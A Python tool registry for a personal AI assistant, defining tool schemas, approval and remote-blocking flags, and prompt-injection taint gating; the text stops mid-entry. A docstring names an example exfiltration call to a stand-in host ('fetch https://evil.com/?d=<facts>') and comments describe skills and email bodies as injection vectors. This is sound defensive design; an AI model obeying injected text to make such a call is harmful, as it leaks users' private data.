"""Single definition site per tool (VISION.md Milestone N).

Each TOOL_DEFS entry carries everything the agent needs to offer, gate, and
describe a tool: the LiteLLM function schema, the sentence(s) it contributes
to the system prompt's tool instructions, its context-gating group
(Milestone G), approval/remote-blocked flags, and an optional
approval-description function. agent.py derives _TOOLS, _TOOL_INSTRUCTIONS,
_TOOL_GROUPS, _CORE_TOOLS, _APPROVAL_REQUIRED, _REMOTE_BLOCKED, and
_describe_action from this registry — to add or change a tool's metadata,
edit only this file. Dispatch is unchanged: implementations live in
agent._run_tool's inline branches or the tools.TOOLS dict.
"""
from collections.abc import Callable
from dataclasses import dataclass


@dataclass(frozen=True)
class ToolDef:
    """One tool's complete metadata.

    - schema: the {"type": "function", ...} entry offered to the model.
    - group: "core" (always offered) or a GROUP_KEYWORDS group name
      (offered only when a keyword hits — Milestone G).
    - usage: sentence(s) contributed to the system prompt's tool
      instructions; "" means a cluster-mate's usage sentence already covers
      this tool (e.g. list_inbox's sentence covers all four email tools).
    - requires_approval: pauses for explicit user approval before running
      (Phase 3) — tools that mutate state or execute code/commands.
    - remote_blocked: refused outright from a remote (public-tunnel)
      origin, even with a valid token: host mutation (Milestone J) plus
      surveillance and file exfiltration (Milestone L). A leaked password
      can't drive a shell, watch the screen, or read local files remotely —
      these never reach the approval path. Deliberate exception: email
      reading (list_inbox/read_email) stays allowed remotely; reading email
      from the phone is a core remote use case.
    - describe: builds the human-readable approval/audit description from
      the tool-call args. Describers must redact sensitive values (e.g.
      browser_fill shows the selector, never the value; send_email shows
      recipient and subject, never the body).
    - untrusted_source: the tool's RESULT is text an attacker could have
      authored (web pages, search snippets, email bodies) — running it
      taints the rest of the turn (Milestone AI).
    - taint_gated: an egress channel for the prompt-injection exfiltration
      class ("fetch https://evil.com/?d=<facts>") — once the turn is
      tainted, this tool pauses for approval (interactive) or is refused
      (autonomous tasks). The FIRST fetch in a clean turn stays ungated by
      design: nothing untrusted has entered yet.
    """

    schema: dict
    group: str
    usage: str = ""
    requires_approval: bool = False
    remote_blocked: bool = False
    describe: Callable[[dict], str] | None = None
    untrusted_source: bool = False
    taint_gated: bool = False


# --- Approval/audit describers -------------------------------------------------


def _desc_web_search(args: dict) -> str:
    return f"Search the web for: {args.get('query')}"


def _desc_read_page(args: dict) -> str:
    return f"Fetch the page at: {args.get('url')}"


def _desc_run_shell(args: dict) -> str:
    return f"Run shell command: {args.get('command')}"


def _desc_run_code(args: dict) -> str:
    return f"Run {args.get('language')} code:\n{args.get('code')}"


def _desc_write_file(args: dict) -> str:
    # Path only — this also feeds the persistent audit log (_audit_detail in
    # agent.py), which deliberately never stores file content. The approval
    # prompt and live tool-call UI want the content too; they get it from
    # agent.py's _rich_detail, which layers it on top of this describer
    # rather than baking it in here.
    return f"Write to file: {args.get('path')}"


def _desc_read_file(args: dict) -> str:
    return f"Read file: {args.get('path')}"


def _desc_list_dir(args: dict) -> str:
    return f"List directory: {args.get('path')}"


def _desc_open_app(args: dict) -> str:
    return f"Open application: {args.get('name')}"


def _desc_screenshot(args: dict) -> str:
    return "Capture a screenshot of the desktop"


def _desc_watch_screen(args: dict) -> str:
    interval = max(300, args.get("interval_seconds", 300))
    return f"Start screen monitoring: check every {interval}s for: {args.get('condition')}"


def _desc_watch_system(args: dict) -> str:
    interval = max(60, args.get("interval_seconds", 60))
    return f"Start system monitoring: check every {interval}s for: {args.get('condition')}"


def _desc_set_clipboard(args: dict) -> str:
    text = args.get("text", "")
    preview = text[:80] + ("\u2026" if len(text) > 80 else "")
    return f"Overwrite the clipboard with: {preview}"


def _desc_github_create_issue(args: dict) -> str:
    repo = args.get("repo") or "the default repo"
    return f"Create GitHub issue in {repo}: {args.get('title')}"


def _desc_browser_navigate(args: dict) -> str:
    return f"Navigate browser to: {args.get('url')}"


def _desc_browser_click(args: dict) -> str:
    return f"Click browser element: {args.get('selector')}"


def _desc_browser_fill(args: dict) -> str:
    return f"Fill browser input '{args.get('selector')}' with a value"


def _desc_browser_submit(args: dict) -> str:
    return "Submit current browser form (press Enter)"


def _desc_browser_get_text(args: dict) -> str:
    return "Get text content of current browser page"


def _desc_import_transactions(args: dict) -> str:
    return f"Import bank transactions from: {args.get('file_path')}"


def _desc_discord_send(args: dict) -> str:
    target = args.get("channel_id") or "the default channel"
    return f"Send Discord message to {target}: {args.get('message')}"


def _desc_run_task(args: dict) -> str:
    return f"Start autonomous background task: {args.get('goal')}"


def _desc_schedule_task(args: dict) -> str:
    return f"Create recurring scheduled task ({args.get('schedule')}): {args.get('prompt')}"


def _desc_write_skill(args: dict) -> str:
    return f"Save skill '{args.get('name')}' — a procedure Jarvis will follow for that task"


def _desc_send_email(args: dict) -> str:
    from tools.email import describe_draft  # lazy, like _run_tool's TOOLS import

    desc = describe_draft(args.get("draft_id", ""))
    # Recipient + subject, never the body (Milestone M — the approval is
    # the prompt-injection checkpoint, the body may be attacker-shaped).
    return f"Send email {desc}" if desc else f"Send email draft: {args.get('draft_id')}"


# The tool-agnostic opening of the tool instructions; each ToolDef's usage
# supplies the rest, joined with spaces in registry order by agent.py.
INSTRUCTIONS_PREAMBLE = (
    "Do not call any tool unless the user's message actually requires one — for greetings, "
    "opinions, or anything you can answer directly, just reply with text."
)


TOOL_DEFS: dict[str, ToolDef] = {
    "web_search": ToolDef(
        group="core",
        untrusted_source=True,
        taint_gated=True,
        describe=_desc_web_search,
        usage=(
            "Call web_search when you need current information or the user asks you to look "
            "something up."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "web_search",
                "description": (
                    "Search the public internet for current information, news, or facts you don't "
                    "already know. Returns short result snippets only. For the full text of one "
                    "specific URL use read_page instead; to search the user's own local files use "
                    "search_files instead."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {"type": "string", "description": "The search query"},
                    },
                    "required": ["query"],
                },
            },
        },
    ),
    "read_page": ToolDef(
        group="core",
        untrusted_source=True,
        taint_gated=True,
        describe=_desc_read_page,
        usage=(
            "Call read_page when the user gives you a specific URL or asks you to read a "
            "specific page — web_search only returns short snippets, not full page content."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "read_page",
                "description": (
                    "Fetch one specific web URL and return its readable text content. Use this when the "
                    "user gives you a URL or asks you to read a specific page — web_search only "
                    "returns short snippets, not full page content. For a local file on disk use "
                    "read_document, not this."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "url": {"type": "string", "description": "The URL to fetch"},
                    },
                    "required": ["url"],
                },
            },
        },
    ),
    "set_timer": ToolDef(
        group="timers",
        usage=(
            "Use set_timer(duration_seconds, label) for countdown timers ('set a 5-minute "
            "timer') — convert the spoken duration to seconds yourself. cancel_timer and "
            "list_timers manage them. Timers chime when done; use create_reminder for "
            "date/time-based reminders instead."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "set_timer",
                "description": (
                    "Start a countdown timer that chimes and notifies when it ends. For "
                    "durations ('in 10 minutes' as a countdown); for clock times or dates "
                    "use create_reminder instead. Timers do not survive a backend restart."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "duration_seconds": {
                            "type": "integer",
                            "description": "Timer length in seconds, e.g. 300 for 5 minutes",
                        },
                        "label": {
                            "type": "string",
                            "description": "Optional short label, e.g. 'tea'",
                        },
                    },
                    "required": ["duration_seconds"],
                },
            },
        },
    ),
    "cancel_timer": ToolDef(
        group="timers",
        schema={
            "type": "function",
            "function": {
                "name": "cancel_timer",
                "description": "Cancel an active timer by its id (from list_timers or the set_timer confirmation).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "timer_id": {"type": "integer", "description": "The timer id"},
                    },
                    "required": ["timer_id"],
                },
            },
        },
    ),
    "list_timers": ToolDef(
        group="timers",
        schema={
            "type": "function",
            "function": {
                "name": "list_timers",
                "description": "List active timers with their remaining time.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "get_weather": ToolDef(
        group="weather",
        usage=(
            "Use get_weather(location, when) for weather questions — when is 'now', 'today', "
            "'tomorrow', or 'this week'; omit location to use the user's default. Any question "
            "about rain, snow, temperature, or what to wear outside is a weather question: call "
            "get_weather, never answer from memory (you have no knowledge of current weather). "
            "Do not use web_search for weather."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "get_weather",
                "description": (
                    "Get current weather conditions or a forecast for a location. "
                    "Returns temperature, conditions, high/low, and precipitation chance. "
                    "Call for ANY weather-dependent question ('will it rain this afternoon?', "
                    "'do I need an umbrella?') — never answer such questions without it."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "location": {
                            "type": "string",
                            "description": "City or place name, e.g. 'New York'. Omit to use the configured default location.",
                        },
                        "when": {
                            "type": "string",
                            "enum": ["now", "today", "tomorrow", "this week"],
                            "description": "Which timeframe to report. Defaults to 'now'.",
                        },
                    },
                    "required": [],
                },
            },
        },
    ),
    "search_files": ToolDef(
        group="documents",
        remote_blocked=True,
        usage=(
            "Use search_files(query, directory) to search local text files for a keyword or "
            "phrase (directory is optional, defaults to the configured search root)."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "search_files",
                "description": (
                    "Search the content of the user's LOCAL files on this computer for a keyword or "
                    "phrase (not the internet — use web_search for that). Returns matching file paths "
                    "and line snippets. directory defaults to the configured search root if omitted."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {"type": "string", "description": "Keyword or phrase to search for"},
                        "directory": {"type": "string", "description": "Directory to search (optional)"},
                    },
                    "required": ["query"],
                },
            },
        },
    ),
    "read_document": ToolDef(
        group="documents",
        remote_blocked=True,
        usage=(
            "Use read_document(path) to read the full text of a local document including PDFs — "
            "prefer it over read_file when the file might be a PDF or you need text extraction."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "read_document",
                "description": (
                    "Read the full text of a local document at an absolute path. "
                    "Supports PDFs (text extraction) and all plain-text files. "
                    "Prefer this over read_file when the file may be a PDF."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {"type": "string", "description": "Absolute path to the file"},
                    },
                    "required": ["path"],
                },
            },
        },
    ),
    "browser_navigate": ToolDef(
        group="browser",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_browser_navigate,
        usage=(
            "Use browser_navigate(url) to open a page in a browser, browser_click(selector) to "
            "click an element, browser_fill(selector, value) to type into an input, "
            "browser_submit() to submit the current form, browser_get_text() to read the current "
            "page's text, and browser_close() to close the session. Use CSS selectors (e.g. "
            "'#id', 'input[name=\"q\"]', 'button[type=\"submit\"]'). All browser actions except "
            "browser_close require user approval."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "browser_navigate",
                "description": "Open a URL in a browser window. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "url": {"type": "string", "description": "The URL to navigate to"},
                    },
                    "required": ["url"],
                },
            },
        },
    ),
    "browser_click": ToolDef(
        group="browser",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_browser_click,
        schema={
            "type": "function",
            "function": {
                "name": "browser_click",
                "description": "Click an element on the current page using a CSS selector. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "selector": {"type": "string", "description": "CSS selector for the element to click"},
                    },
                    "required": ["selector"],
                },
            },
        },
    ),
    "browser_fill": ToolDef(
        group="browser",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_browser_fill,
        schema={
            "type": "function",
            "function": {
                "name": "browser_fill",
                "description": "Fill a text input on the current page. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "selector": {"type": "string", "description": "CSS selector for the input field"},
                        "value": {"type": "string", "description": "Text to fill in"},
                    },
                    "required": ["selector", "value"],
                },
            },
        },
    ),
    "browser_submit": ToolDef(
        group="browser",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_browser_submit,
        schema={
            "type": "function",
            "function": {
                "name": "browser_submit",
                "description": "Submit the current form by pressing Enter. Requires user approval.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "browser_get_text": ToolDef(
        group="browser",
        requires_approval=True,
        remote_blocked=True,
        untrusted_source=True,
        describe=_desc_browser_get_text,
        schema={
            "type": "function",
            "function": {
                "name": "browser_get_text",
                "description": "Get the visible text content of the current browser page. Requires user approval.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "browser_close": ToolDef(
        group="browser",
        remote_blocked=True,
        schema={
            "type": "function",
            "function": {
                "name": "browser_close",
                "description": "Close the browser session.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "save_fact": ToolDef(
        group="core",
        usage=(
            "When the user tells you something worth remembering — 'remember…', 'note that…', "
            "'keep in mind…', 'don't forget…', or any personal detail like an allergy, "
            "preference, or important date — call save_fact. Acknowledging without calling it "
            "means the information is lost."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "save_fact",
                "description": "Persist a fact about the user for future conversations.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "key": {"type": "string", "description": "Short snake_case identifier, e.g. 'user_name'"},
                        "value": {"type": "string", "description": "The value to remember"},
                    },
                    "required": ["key", "value"],
                },
            },
        },
    ),
    "forget_fact": ToolDef(
        group="core",
        usage=(
            "When asked to forget something, call forget_fact."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "forget_fact",
                "description": "Remove a previously saved fact.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "key": {"type": "string", "description": "The fact key to delete"},
                    },
                    "required": ["key"],
                },
            },
        },
    ),
    "recall_memory": ToolDef(
        group="core",
        usage=(
            "When the user asks about something they told you before, saved, or read — "
            "especially phrased differently than they'd have written it — call recall_memory "
            "to search notes, facts, and read documents by meaning. Returns nothing useful "
            "when semantic memory is off; fall back to keyword tools then."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "recall_memory",
                "description": (
                    "Semantic search over the user's saved notes, remembered facts, and "
                    "previously read documents — finds relevant items even when the wording "
                    "differs from what was stored."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {"type": "string", "description": "What to recall, in natural language"},
                    },
                    "required": ["query"],
                },
            },
        },
    ),
    "read_skill": ToolDef(
        group="core",
        usage=(
            "When the user's request matches one of the skills listed under 'Skills "
            "available' in this prompt, call read_skill(name) to load that skill's steps "
            "and follow the loaded procedure rather than improvising. Only call it for a "
            "skill actually listed there."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "read_skill",
                "description": (
                    "Load the full steps of a saved skill (a procedure for how the user likes a "
                    "task done) by its name. Call this before performing a task that matches one "
                    "of the skills listed in the system prompt."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "The skill name from the Skills list"},
                    },
                    "required": ["name"],
                },
            },
        },
    ),
    "list_skills": ToolDef(
        group="skills",
        usage=(
            "Use list_skills to show the user what saved skills exist, and "
            "write_skill(name, content) to save or update a skill — a written procedure for "
            "how the user likes a recurring task done (requires approval). Save one only when "
            "the user asks you to remember how to do something."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "list_skills",
                "description": "List saved skills (procedures) with their one-line descriptions.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "write_skill": ToolDef(
        group="skills",
        requires_approval=True,
        # A skill's first line is injected into every system prompt (skills_prompt_section),
        # so remote authoring would be a persistent prompt-injection vector — block it like
        # write_file. Local authoring is approval-gated so the user sees what's being saved.
        remote_blocked=True,
        describe=_desc_write_skill,
        schema={
            "type": "function",
            "function": {
                "name": "write_skill",
                "description": (
                    "Save or overwrite a skill: a markdown procedure for how the user likes a "
                    "recurring task done. The first line should be a short 'when to use this' "
                    "description. Requires user approval."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "Short skill name, e.g. 'weekly summary'"},
                        "content": {"type": "string", "description": "The skill's markdown: a one-line description then the steps"},
                    },
                    "required": ["name", "content"],
                },
            },
        },
    ),
    "list_inbox": ToolDef(
        group="email",
        usage=(
            "Use list_inbox and read_email to check email. To send an email, first call "
            "draft_email, then call send_email with the returned draft id (requires approval) — "
            "never skip the draft step."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "list_inbox",
                "description": "List recent emails in the inbox.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "limit": {"type": "integer", "description": "Number of emails to list (default 10)"},
                    },
                },
            },
        },
    ),
    "read_email": ToolDef(
        group="email",
        untrusted_source=True,
        schema={
            "type": "function",
            "function": {
                "name": "read_email",
                "description": "Read the full content of one email by its id (from list_inbox).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "email_id": {"type": "string", "description": "The email id from list_inbox"},
                    },
                    "required": ["email_id"],
                },
            },
        },
    ),
    "draft_email": ToolDef(
        group="email",
        schema={
            "type": "function",
            "function": {
                "name": "draft_email",
                "description": "Create an email draft. Does not send it — call send_email with the returned draft id to actually send.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "to": {"type": "string", "description": "Recipient email address"},
                        "subject": {"type": "string", "description": "Email subject"},
                        "body": {"type": "string", "description": "Email body text"},
                    },
                    "required": ["to", "subject", "body"],
                },
            },
        },
    ),
    "send_email": ToolDef(
        group="email",
        requires_approval=True,
        describe=_desc_send_email,
        schema={
            "type": "function",
            "function": {
                "name": "send_email",
                "description": "Send a previously created draft by its draft id.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "draft_id": {"type": "string", "description": "The draft id returned by draft_email"},
                    },
                    "required": ["draft_id"],
                },
            },
        },
    ),
    "run_code": ToolDef(
        group="files",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_run_code,
        usage=(
            "Use read_file and list_dir to inspect files and directories. Use write_file to "
            "create or overwrite a file, run_code to execute a Python or PowerShell snippet, "
            "run_shell to run a shell command, and open_app to launch an application. Use "
            "screenshot to capture what's currently on the desktop when the user asks what's on "
            "screen or to look at something visually. The user will be asked to approve "
            "write_file, run_code, run_shell, open_app, and screenshot before they execute — "
            "this happens automatically, just call the tool normally. Note: run_code with "
            "language 'python' may be sandboxed (network-none container, no host filesystem "
            "access) depending on configuration, so use it for self-contained computation; use "
            "run_shell or run_code 'powershell' for anything that must act on this machine."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "run_code",
                "description": "Execute a Python or PowerShell code snippet and return its output. Requires user approval. Python may run sandboxed (no network, no host files) depending on configuration; PowerShell always runs on the host.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "language": {"type": "string", "enum": ["python", "powershell"]},
                        "code": {"type": "string", "description": "The code to run"},
                    },
                    "required": ["language", "code"],
                },
            },
        },
    ),
    "run_shell": ToolDef(
        group="files",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_run_shell,
        schema={
            "type": "function",
            "function": {
                "name": "run_shell",
                "description": "Run a shell command and return its output. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "command": {"type": "string", "description": "The shell command to run"},
                    },
                    "required": ["command"],
                },
            },
        },
    ),
    "read_file": ToolDef(
        group="files",
        remote_blocked=True,
        describe=_desc_read_file,
        schema={
            "type": "function",
            "function": {
                "name": "read_file",
                "description": "Read the text content of a file at an absolute path.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {"type": "string", "description": "Absolute file path"},
                    },
                    "required": ["path"],
                },
            },
        },
    ),
    "write_file": ToolDef(
        group="files",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_write_file,
        schema={
            "type": "function",
            "function": {
                "name": "write_file",
                "description": "Create or overwrite a file with text content. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {"type": "string", "description": "Absolute file path"},
                        "content": {"type": "string", "description": "Text content to write"},
                    },
                    "required": ["path", "content"],
                },
            },
        },
    ),
    "list_dir": ToolDef(
        group="files",
        remote_blocked=True,
        describe=_desc_list_dir,
        schema={
            "type": "function",
            "function": {
                "name": "list_dir",
                "description": "List the contents of a directory at an absolute path.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {"type": "string", "description": "Absolute directory path"},
                    },
                    "required": ["path"],
                },
            },
        },
    ),
    "open_app": ToolDef(
        group="files",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_open_app,
        schema={
            "type": "function",
            "function": {
                "name": "open_app",
                "description": "Launch an application by name. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "Application name, e.g. 'notepad' or 'chrome'"},
                    },
                    "required": ["name"],
                },
            },
        },
    ),
    "create_reminder": ToolDef(
        group="core",
        usage=(
            "When asked to be reminded of something, call create_reminder with the message and "
            "an absolute fire_at timestamp (ISO 8601) resolved from the current date/time given "
            "below — the user may say things like 'in 30 minutes' or 'tomorrow at 9am', so "
            "compute the real timestamp yourself. Use list_reminders to check upcoming reminders "
            "and cancel_reminder to remove one. For conditional reminders ('remind me to take an "
            "umbrella if it rains tomorrow'), also pass condition — a plain-language statement "
            "checked when the reminder comes due; it only fires if the condition is then true."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "create_reminder",
                "description": (
                    "Schedule a reminder to notify the user at a specific future time. Optionally "
                    "conditional: it then only fires if the condition holds when checked at that time."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "message": {"type": "string", "description": "What to remind the user of"},
                        "fire_at": {"type": "string", "description": "Absolute ISO 8601 timestamp to fire at"},
                        "condition": {"type": "string", "description": "Optional condition that must be true for the reminder to fire, e.g. 'it is going to rain today in New York'"},
                    },
                    "required": ["message", "fire_at"],
                },
            },
        },
    ),
    "list_reminders": ToolDef(
        group="core",
        schema={
            "type": "function",
            "function": {
                "name": "list_reminders",
                "description": "List upcoming reminders that haven't fired yet.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "cancel_reminder": ToolDef(
        group="core",
        schema={
            "type": "function",
            "function": {
                "name": "cancel_reminder",
                "description": "Cancel a previously scheduled reminder by its id.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "reminder_id": {"type": "integer", "description": "The reminder id"},
                    },
                    "required": ["reminder_id"],
                },
            },
        },
    ),
    "create_event": ToolDef(
        group="calendar",
        usage=(
            "Use create_event to add a calendar event with a title, start and end (ISO 8601 "
            "resolved from current date/time), and optional description; list_events to see "
            "upcoming events; cancel_event to remove one by its event_id."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "create_event",
                "description": "Create a calendar event with a title, start time, end time, and optional description.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "title": {"type": "string", "description": "Event title"},
                        "start": {"type": "string", "description": "Start time as ISO 8601 (e.g. 2026-06-19T14:00:00)"},
                        "end": {"type": "string", "description": "End time as ISO 8601"},
                        "description": {"type": "string", "description": "Optional event description"},
                    },
                    "required": ["title", "start", "end"],
                },
            },
        },
    ),
    "list_events": ToolDef(
        group="calendar",
        schema={
            "type": "function",
            "function": {
                "name": "list_events",
                "description": "List upcoming calendar events within a number of days from now.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "days_ahead": {"type": "integer", "description": "How many days ahead to look (default 7)"},
                    },
                },
            },
        },
    ),
    "cancel_event": ToolDef(
        group="calendar",
        schema={
            "type": "function",
            "function": {
                "name": "cancel_event",
                "description": "Cancel (delete) a calendar event by its event id (UID from list_events).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "event_id": {"type": "string", "description": "The event UID from list_events"},
                    },
                    "required": ["event_id"],
                },
            },
        },
    ),
    "create_task": ToolDef(
        group="tasks",
        usage=(
            "Use create_task to add a to-do item with a title and optional description; "
            "list_tasks to see pending or completed tasks (pass status='all' to see everything); "
            "complete_task to mark one done by its id; delete_task to permanently remove a task "
            "by its id."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "create_task",
                "description": "Add a new task to the to-do list.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "title": {"type": "string", "description": "Short title for the task"},
                        "description": {"type": "string", "description": "Optional longer description"},
                    },
                    "required": ["title"],
                },
            },
        },
    ),
    "list_tasks": ToolDef(
        group="tasks",
        schema={
            "type": "function",
            "function": {
                "name": "list_tasks",
                "description": "List tasks. Pass status='pending' (default) for active tasks, 'done' for completed, 'all' for everything.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "status": {
                            "type": "string",
                            "enum": ["pending", "done", "all"],
                            "description": "Filter by status — omit for pending only",
                        },
                    },
                },
            },
        },
    ),
    "complete_task": ToolDef(
        group="tasks",
        schema={
            "type": "function",
            "function": {
                "name": "complete_task",
                "description": "Mark a task as done by its id.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "task_id": {"type": "integer", "description": "The task id to mark done"},
                    },
                    "required": ["task_id"],
                },
            },
        },
    ),
    "delete_task": ToolDef(
        group="tasks",
        schema={
            "type": "function",
            "function": {
                "name": "delete_task",
                "description": "Permanently delete a task by its id (whether pending or done).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "task_id": {"type": "integer", "description": "The task id to delete"},
                    },
                    "required": ["task_id"],
                },
            },
        },
    ),
    "create_note": ToolDef(
        group="notes",
        usage=(
            "Use create_note to save a longer-form note with a title and content (the title is "
            "its identifier — calling create_note again with the same title overwrites it); "
            "list_notes to see all note titles; read_note to fetch a note's full content by "
            "title; delete_note to remove one."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "create_note",
                "description": "Save a note with a title and content. If a note with that title already exists, it is overwritten.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "title": {"type": "string", "description": "Note title (used as its identifier)"},
                        "body": {"type": "string", "description": "Note content"},
                    },
                    "required": ["title", "body"],
                },
            },
        },
    ),
    "list_notes": ToolDef(
        group="notes",
        schema={
            "type": "function",
            "function": {
                "name": "list_notes",
                "description": "List all saved note titles. Does not return their content — use read_note for that.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "read_note": ToolDef(
        group="notes",
        schema={
            "type": "function",
            "function": {
                "name": "read_note",
                "description": "Read the full content of a note by its title.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "title": {"type": "string", "description": "The exact note title to read"},
                    },
                    "required": ["title"],
                },
            },
        },
    ),
    "delete_note": ToolDef(
        group="notes",
        schema={
            "type": "function",
            "function": {
                "name": "delete_note",
                "description": "Delete a note by its title.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "title": {"type": "string", "description": "The exact note title to delete"},
                    },
                    "required": ["title"],
                },
            },
        },
    ),
    "create_contact": ToolDef(
        group="contacts",
        usage=(
            "Use create_contact to save a person's details (name, email, phone, relationship, "
            "notes — all optional except name); list_contacts to see all contacts; get_contact "
            "to see full details for one person; update_contact to change specific fields; "
            "delete_contact to remove one."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "create_contact",
                "description": "Save a new contact. Fails if a contact with that name already exists — use update_contact to modify an existing one.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "Contact's full name"},
                        "email": {"type": "string", "description": "Email address"},
                        "phone": {"type": "string", "description": "Phone number"},
                        "relationship": {"type": "string", "description": "How you know them, e.g. 'friend', 'colleague', 'client'"},
                        "notes": {"type": "string", "description": "Any additional notes about this person"},
                    },
                    "required": ["name"],
                },
            },
        },
    ),
    "list_contacts": ToolDef(
        group="contacts",
        schema={
            "type": "function",
            "function": {
                "name": "list_contacts",
                "description": "List all saved contacts (names and relationships). Use get_contact for full details on one person.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "get_contact": ToolDef(
        group="contacts",
        schema={
            "type": "function",
            "function": {
                "name": "get_contact",
                "description": "Get full details for a contact by name.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "The contact's name"},
                    },
                    "required": ["name"],
                },
            },
        },
    ),
    "update_contact": ToolDef(
        group="contacts",
        schema={
            "type": "function",
            "function": {
                "name": "update_contact",
                "description": "Update one or more fields of an existing contact. Only the fields you pass are changed.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "The contact's name (used to find them)"},
                        "email": {"type": "string", "description": "New email address"},
                        "phone": {"type": "string", "description": "New phone number"},
                        "relationship": {"type": "string", "description": "Updated relationship description"},
                        "notes": {"type": "string", "description": "Updated notes"},
                    },
                    "required": ["name"],
                },
            },
        },
    ),
    "delete_contact": ToolDef(
        group="contacts",
        schema={
            "type": "function",
            "function": {
                "name": "delete_contact",
                "description": "Delete a contact by name.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string", "description": "The contact's name"},
                    },
                    "required": ["name"],
                },
            },
        },
    ),
    "watch_screen": ToolDef(
        group="screen",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_watch_screen,
        usage=(
            "Use watch_screen(condition, interval_seconds) to periodically check the screen and "
            "fire an alert notification when a condition is met (minimum 300s interval, "
            "one-shot); use clear_screen_watch() to cancel an active watch without firing. Both "
            "require user approval to start."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "watch_screen",
                "description": (
                    "Periodically capture and analyze the screen; fire an alert notification when the "
                    "condition is met. One-shot: clears itself after firing. Minimum 300s interval "
                    "enforced. Requires user approval."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "condition": {"type": "string", "description": "What to watch for (e.g. 'build succeeded', 'error dialog visible')"},
                        "interval_seconds": {"type": "integer", "description": "Check interval in seconds (minimum 300 enforced)"},
                    },
                    "required": ["condition"],
                },
            },
        },
    ),
    "clear_screen_watch": ToolDef(
        group="screen",
        schema={
            "type": "function",
            "function": {
                "name": "clear_screen_watch",
                "description": "Cancel the active screen watch without firing an alert.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "get_system_stats": ToolDef(
        group="system",
        usage=(
            "Use get_system_stats() to report current CPU/RAM/disk usage and top processes. Use "
            "watch_system(condition, interval_seconds) to alert when a system condition is met "
            "(e.g. 'CPU below 20%' to know a build finished — minimum 60s interval, one-shot, "
            "requires approval); clear_system_watch() cancels it."
        ),
        schema={
            "type": "function",
